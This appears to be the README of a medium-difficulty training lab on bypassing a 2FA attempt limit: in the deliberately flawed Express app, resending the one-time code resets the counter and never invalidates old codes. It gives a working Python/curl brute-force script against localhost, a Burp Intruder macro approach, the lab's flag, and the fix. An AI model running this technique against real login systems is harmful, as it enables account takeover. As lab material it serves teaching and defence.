# 2FA/OTP Bypass — Medium (Resend Resets Everything)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Medium — attempt limit is real, but resend defeats it

## Real-World Context

A very common real pattern: HackerOne report #2529780 documented an OTP that remained valid/reusable even after a new one was generated. Combined with "resend resets my attempt counter" (a frequent companion bug), an attacker can keep resetting their guess budget indefinitely while every previously issued code stays live — turning a "3 attempts" limit into effectively unlimited attempts against a growing pool of valid answers.

**Lab-scale note:** the code here is 2 digits (00-99) instead of a real app's 4-6 digits, purely so the full attack completes in a reasonable number of requests. The technique is identical either way — a real 6-digit target just needs a properly automated/scripted attack (Burp Intruder or Turbo Intruder with a macro that resends between attempts) rather than a five-minute manual demo.

## Objective

Log in as `jdoe` by brute-forcing the 2FA code — you'll need to resend to keep your attempt budget alive.

Flag: `FLAG{otp_bypass_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8502
```
Visit: `http://localhost:8502/login` (jdoe / letmein), then the OTP page has Verify and Resend buttons.

## Tools to Use

- **Burp Suite Intruder with a macro** — the real tool for this: configure a macro that calls `/resend-otp` every 3 requests, so Intruder's normal "Sniper" sweep through 00-99 never actually hits the lockout.
- **curl / a small script** — for understanding and proving the technique manually first (see below) before reaching for Burp's macro feature.

## Hints

1. Confirm the lockout is real: guess wrong 3 times in a row without resending. You should get blocked on the 4th.
2. Now try: resend, guess 3 different values, resend again, guess 3 more different values, repeat. Sweep systematically through 00-99 rather than randomly.
3. Old codes are never invalidated — every resend just makes MORE codes simultaneously valid, not fewer. You're not just resetting your budget, you're growing your odds.

## Curl / Script Hints

```bash
# Log in first (via browser or curl) to establish a pending OTP for jdoe, then:

python3 -c "
import subprocess
username = 'jdoe'
n = 0
for cycle in range(40):
    subprocess.run(['curl','-s','-X','POST','http://localhost:8502/resend-otp','-d',f'username={username}'])
    for g in range(3):
        code = str((cycle*3+g) % 100).zfill(2)
        n += 1
        r = subprocess.run(['curl','-s','-X','POST','http://localhost:8502/verify-otp','-d',f'username={username}&otp={code}'], capture_output=True, text=True)
        if 'FLAG' in r.stdout:
            print(f'SUCCESS after {n} guesses, code={code}')
            print(r.stdout)
            exit()
"
```

## What's Actually Happening

```js
function issueNewCode(username) {
  otpState[username].validCodes.add(code);        // 🚨 old codes never removed
  otpState[username].attemptsRemaining = MAX_ATTEMPTS; // 🚨 resets every time
}
```
Real fix: invalidate all previously issued codes the moment a new one is requested (only the latest code should ever be valid), and rate-limit the resend action itself, separately from — and in addition to — the per-code attempt limit.
